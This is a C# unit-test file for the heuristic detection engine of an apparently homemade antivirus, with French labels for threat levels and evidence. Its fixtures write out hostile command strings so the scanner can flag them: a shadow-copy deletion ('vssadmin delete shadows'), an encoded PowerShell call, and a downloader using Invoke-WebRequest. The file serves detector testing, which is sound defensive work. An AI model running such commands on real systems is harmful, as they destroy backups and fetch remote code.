using System.Security.Cryptography;
using System.Text;
using Antivirus.Core;
using Antivirus.Signatures.Database;
using Antivirus.Signatures.Engine;
using Antivirus.Signatures.Hashing;
using Antivirus.Signatures.Heuristics;
using Microsoft.Data.Sqlite;

namespace Antivirus.Signatures.Tests;

public sealed class HeuristicEngineTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "av-heur-" + Guid.NewGuid().ToString("N"));
    private readonly HeuristicEngine _engine = new(new Sha256FileHasher());

    public HeuristicEngineTests() => Directory.CreateDirectory(_dir);

    public void Dispose()
    {
        SqliteConnection.ClearAllPools();
        try { Directory.Delete(_dir, recursive: true); } catch (IOException) { }
    }

    private string Create(string name, byte[] content)
    {
        string path = Path.Combine(_dir, name);
        File.WriteAllBytes(path, content);
        return path;
    }

    private static byte[] Text(string s) => Encoding.ASCII.GetBytes(s);

    [Fact]
    public void Entropy_OfUniformData_IsZero_AndOfAllBytesIsEight()
    {
        Assert.Equal(0.0, EntropyCalculator.Compute(new byte[1000]), 5);

        byte[] allBytes = Enumerable.Range(0, 256).Select(i => (byte)i).ToArray();
        Assert.Equal(8.0, EntropyCalculator.Compute(allBytes), 5);
    }

    [Fact]
    public async Task BenignTextFile_IsLowThreat()
    {
        string path = Create("notes.txt", Text("Bonjour, ceci est une note de cours."));

        var result = await _engine.ScanFileAsync(path);

        Assert.Equal(ThreatLevel.Faible, result.Level);
        Assert.Empty(result.Evidence);
        Assert.False(result.IsDegraded);
        Assert.NotNull(result.File.Sha256);
    }

    [Fact]
    public async Task DisguisedExecutable_IsDetected()
    {
        byte[] content = Text("MZ" + new string('A', 200));
        string path = Create("photo.jpg", content);

        var result = await _engine.ScanFileAsync(path);

        Assert.Contains(result.Evidence, e => e.Name == "Exécutable déguisé");
        Assert.True(result.Level >= ThreatLevel.Moyen);
    }

    [Fact]
    public async Task DoubleExtension_IsDetected()
    {
        string path = Create("facture.pdf.exe", Text("contenu quelconque"));

        var result = await _engine.ScanFileAsync(path);

        Assert.Contains(result.Evidence, e => e.Name == "Double extension");
        Assert.True(result.Level >= ThreatLevel.Moyen);
    }

    [Fact]
    public async Task HighEntropyExecutable_IsDetected()
    {
        byte[] random = RandomNumberGenerator.GetBytes(100_000);
        string path = Create("packed.exe", random);

        var result = await _engine.ScanFileAsync(path);

        Assert.Contains(result.Evidence, e => e.Name == "Entropie élevée");
    }

    [Fact]
    public async Task EncodedPowerShell_IsDetected()
    {
        string script = "powershell -EncodedCommand AAAA ; [Convert]::FromBase64String('x')";
        string path = Create("run.ps1", Text(script));

        var result = await _engine.ScanFileAsync(path);

        Assert.Contains(result.Evidence, e => e.Name == "Script encodé");
        Assert.True(result.Level >= ThreatLevel.Moyen);
    }

    [Fact]
    public async Task ShadowCopyDeletion_PlusDownloader_IsHighButNeverCritical()
    {
        string script = "vssadmin delete shadows /all /quiet & powershell Invoke-WebRequest http://x -EncodedCommand AAAA";
        string path = Create("evil.bat", Text(script));

        var result = await _engine.ScanFileAsync(path);

        Assert.Equal(ThreatLevel.Eleve, result.Level);   // plafonné : seule une signature donne Critique
        Assert.InRange(result.Score, 0.5, 1.0);
        Assert.True(result.Evidence.Count >= 3);
    }

    [Fact]
    public async Task MissingFile_ReturnsDegradedResult()
    {
        var result = await _engine.ScanFileAsync(Path.Combine(_dir, "absent.exe"));

        Assert.True(result.IsDegraded);
        Assert.False(string.IsNullOrEmpty(result.Evidence[0].Explanation));
    }

    [Fact]
    public async Task Composite_KnownHash_IsCritical_AndMergesEvidences()
    {
        byte[] content = Text("vssadmin delete shadows /all");
        string path = Create("combo.bat", content);
        string hash = Convert.ToHexStringLower(SHA256.HashData(content));

        var store = new SignatureStore(Path.Combine(_dir, "sig.db"));
        await store.InitializeAsync();
        await store.ImportAsync(new[] { $"{hash};Test.Ransom;Critique" });

        var hasher = new Sha256FileHasher();
        var composite = new CompositeSignatureEngine(new SignatureEngine(store, hasher), new HeuristicEngine(hasher));

        var result = await composite.ScanFileAsync(path);

        Assert.Equal(ThreatLevel.Critique, result.Level);
                Assert.Contains(result.Evidence, e => e.Name == "Signature connue");
        Assert.Contains(result.Evidence, e => e.Name == "Commande de sabotage");
        Assert.Equal(hash, result.File.Sha256);
    }

    [Fact]
    public void Composite_WithoutEngines_Throws()
    {
        Assert.Throws<ArgumentException>(() => new CompositeSignatureEngine());
    }
}
